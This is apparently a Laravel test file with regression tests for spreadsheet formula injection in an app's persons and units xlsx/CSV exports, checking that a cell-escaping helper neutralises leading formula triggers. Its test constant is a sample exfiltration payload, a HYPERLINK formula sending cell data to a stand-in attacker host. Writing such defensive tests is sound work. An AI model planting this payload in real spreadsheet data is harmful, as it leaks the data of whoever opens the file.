<?php

namespace Tests\Feature;

use App\Exports\PersonsExport;
use App\Exports\UnitsExport;
use App\Models\Person;
use App\Models\Unit;
use App\Support\ExcelCell;
use Database\Seeders\PermissionSeeder;
use Illuminate\Foundation\Testing\RefreshDatabase;
use Illuminate\Support\Facades\Session;
use Maatwebsite\Excel\DefaultValueBinder;
use PhpOffice\PhpSpreadsheet\Cell\Coordinate;
use PhpOffice\PhpSpreadsheet\Cell\DataType;
use PhpOffice\PhpSpreadsheet\IOFactory;
use Tests\Support\Concerns\InteractsWithSignedDownloads;
use Tests\Support\Concerns\InteractsWithTestSetup;
use Tests\TestCase;

covers(ExcelCell::class);

/**
 * Regression tests for issue #886 (Excel formula injection, CWE-1236).
 *
 * A stored value starting with '=' binds as TYPE_FORMULA in the served
 * sheet. The fix prefixes it with a single quote at map() time so the
 * cell stays TYPE_STRING in the persons/units xlsx exports.
 */
class ExcelFormulaEscapeTest extends TestCase
{
    use InteractsWithSignedDownloads;
    use InteractsWithTestSetup;
    use RefreshDatabase;

    private const PAYLOAD = '=HYPERLINK("https://attacker.test/?d="&A1,"open")';

    protected function setUp(): void
    {
        parent::setUp();
        Session::flush();
        $this->seed(PermissionSeeder::class);
        $this->seedLookupTables();
    }

    public function test_escape_prefixes_leading_equals_and_passes_rest_through(): void
    {
        $this->assertSame("'".self::PAYLOAD, ExcelCell::escape(self::PAYLOAD));
        $this->assertSame('-1+2', ExcelCell::escape('-1+2'));
        $this->assertSame('@mention', ExcelCell::escape('@mention'));
        $this->assertSame('', ExcelCell::escape(''));
        $this->assertSame(2, ExcelCell::escape(2));
        $this->assertNull(ExcelCell::escape(null));
    }

    public function test_unescape_reverses_escape_only_for_equals_prefixed_values(): void
    {
        // #1748: the restore paths read the stored, escaped form back into a
        // column, so they need the exact inverse of escape().
        $this->assertSame(self::PAYLOAD, ExcelCell::unescape(ExcelCell::escape(self::PAYLOAD)));
        $this->assertSame('=', ExcelCell::unescape("'="));
        $this->assertSame('-1+2', ExcelCell::unescape('-1+2'));
        $this->assertSame("'abc", ExcelCell::unescape("'abc"));
        $this->assertSame('', ExcelCell::unescape(''));
    }

    public function test_persons_export_escapes_formula_payload(): void
    {
        ['user' => $user, 'unit' => $unit] = $this->createUserWithUnit(['kargozini']);

        $person = Person::factory()->create([
            'f_name' => self::PAYLOAD,
            'l_name' => 'عسگری',
            'u_id' => $unit->id,
        ]);

        $export = new PersonsExport(Person::query()->where('id', $person->id));
        $row = $export->map($person->fresh(['semat', 'tahsil', 'estekhdam', 'radif', 'unit']));

        $this->assertContains("'".self::PAYLOAD, $row);

        // The escaped value must bind as string, not formula.
        $binder = new DefaultValueBinder;
        $this->assertSame(
            DataType::TYPE_STRING,
            $binder->dataTypeForValue("'".self::PAYLOAD)
        );
        $this->assertSame(
            DataType::TYPE_FORMULA,
            $binder->dataTypeForValue(self::PAYLOAD),
            'Precondition: the raw payload really binds as a formula on this stack.'
        );

        $this->actingAs($user);
    }

    public function test_units_export_escapes_formula_payload(): void
    {
        ['user' => $user] = $this->createUserWithUnit(['organization']);
        $this->actingAs($user);

        $unit = Unit::factory()->create(['name' => self::PAYLOAD]);

        $export = new UnitsExport(
            collect([$unit]),
            [$unit->id => ['path' => self::PAYLOAD, 'depth' => 0, 'parent_name' => self::PAYLOAD]]
        );
        $row = $export->map($export->collection()->first());

        $this->assertContains("'".self::PAYLOAD, $row);
        $this->assertNotContains(self::PAYLOAD, $row);
    }

    /**
     * Download the persons xlsx through the real signed route and return the
     * نام column cells as [value, dataType] pairs.
     *
     * @return list<array{0: mixed, 1: string}>
     */
    private function personsExportNameCells(): array
    {
        $response = $this->get($this->signedDownloadUrl('kargozini.persons.export'));
        $response->assertOk();

        $tmp = tempnam(sys_get_temp_dir(), 'persons-xlsx').'.xlsx';
        copy($response->baseResponse->getFile()->getPathname(), $tmp);
        $spreadsheet = IOFactory::load($tmp);
        $sheet = $spreadsheet->getActiveSheet();

        $nameColumn = array_search('نام', (new PersonsExport(Person::query()))->headings(), true);
        $this->assertNotFalse($nameColumn, 'headings() lost the name column');
        $letter = Coordinate::stringFromColumnIndex($nameColumn + 1);

        $cells = [];
        for ($r = 2; $r <= $sheet->getHighestDataRow(); $r++) {
            $cell = $sheet->getCell($letter.$r);
            $cells[] = [$cell->getValue(), $cell->getDataType()];
        }

        $spreadsheet->disconnectWorksheets();
        unlink($tmp);

        return $cells;
    }

    public function test_persons_export_route_escapes_payload_in_xlsx(): void
    {
        ['user' => $user, 'unit' => $unit] = $this->createUserWithUnit(['kargozini']);
        $this->actingAs($user);

        Person::factory()->create([
            'f_name' => self::PAYLOAD,
            'l_name' => 'عسگری',
            'u_id' => $unit->id,
        ]);

        $cells = $this->personsExportNameCells();

        // The payload cell must bind as string, not formula.
        $this->assertContains(
            ["'".self::PAYLOAD, DataType::TYPE_STRING],
            $cells,
            'The exported sheet has no row carrying the escaped payload; got: '.json_encode($cells)
        );
        $this->assertNotContains(self::PAYLOAD, array_column($cells, 0));
    }

    // ==================== CSV-only triggers (#1766) ====================

    public function test_escape_for_csv_prefixes_every_trigger_and_leaves_the_rest(): void
    {
        $this->assertSame("'+1", ExcelCell::escapeForCsv('+1'));
        $this->assertSame("'-1", ExcelCell::escapeForCsv('-1'));
        $this->assertSame("'@SUM(1+1)", ExcelCell::escapeForCsv('@SUM(1+1)'));
        $this->assertSame("'\t=1+1", ExcelCell::escapeForCsv("\t=1+1"));
        $this->assertSame("'\r=1+1", ExcelCell::escapeForCsv("\r=1+1"));

        // '|' and '%' are not leading-formula triggers, so legitimate values
        // must survive untouched (gate correction: do not escape them).
        $this->assertSame('|summary', ExcelCell::escapeForCsv('|summary'));
        $this->assertSame('%total', ExcelCell::escapeForCsv('%total'));
        $this->assertSame('Mozilla/5.0', ExcelCell::escapeForCsv('Mozilla/5.0'));
        $this->assertSame(2, ExcelCell::escapeForCsv(2));
        $this->assertSame('', ExcelCell::escapeForCsv(''));
        $this->assertNull(ExcelCell::escapeForCsv(null));
    }

    public function test_escape_for_csv_is_not_double_applied_after_escape(): void
    {
        $this->assertSame("'=1+1", ExcelCell::escapeForCsv(ExcelCell::escape('=1+1')));
    }

    public function test_escape_still_does_not_touch_plus_minus_at(): void
    {
        // xlsx binds these as strings, so the shared guard must keep leaving
        // them alone — otherwise '-1+2' / '@mention' would be corrupted.
        $this->assertSame('+2+2', ExcelCell::escape('+2+2'));
        $this->assertSame('-1+2', ExcelCell::escape('-1+2'));
        $this->assertSame('@mention', ExcelCell::escape('@mention'));
    }

    public function test_csv_escaping_composes_over_the_export_map(): void
    {
        // No preserved export route serves CSV (persons/units are xlsx-only),
        // so pin the composition a CSV writer must apply over map() output:
        // escape() first (xlsx '=' guard), then escapeForCsv() for the
        // remaining triggers — each value prefixed exactly once.
        $values = ['=1+1', '+2+2', '-1+2', '@SUM(1+1)', "\t=1+1", "\r=1+1"];

        foreach ($values as $value) {
            $this->assertSame(
                "'".$value,
                ExcelCell::escapeForCsv(ExcelCell::escape($value)),
                'CSV composition must escape: '.json_encode($value)
            );
        }
    }

    public function test_xlsx_export_of_the_same_values_is_unchanged(): void
    {
        ['user' => $user, 'unit' => $unit] = $this->createUserWithUnit(['kargozini']);
        $this->actingAs($user);

        $values = ['+2+2', '-1+2', '@SUM(1+1)'];

        foreach ($values as $value) {
            Person::factory()->create([
                'f_name' => $value,
                'l_name' => 'عسگری',
                'u_id' => $unit->id,
            ]);
        }

        $cells = $this->personsExportNameCells();

        foreach ($values as $value) {
            $this->assertContains(
                [$value, DataType::TYPE_STRING],
                $cells,
                'xlsx must carry the value unchanged as a string: '.json_encode($value)
            );
            $this->assertNotContains("'".$value, array_column($cells, 0));
        }
    }

    public function test_export_never_persists_the_escaped_form(): void
    {
        ['user' => $user, 'unit' => $unit] = $this->createUserWithUnit(['kargozini']);
        $this->actingAs($user);

        $person = Person::factory()->create([
            'f_name' => self::PAYLOAD,
            'l_name' => 'عسگری',
            'u_id' => $unit->id,
        ]);

        $this->personsExportNameCells();

        $this->assertSame(self::PAYLOAD, $person->fresh()->f_name);
    }
}
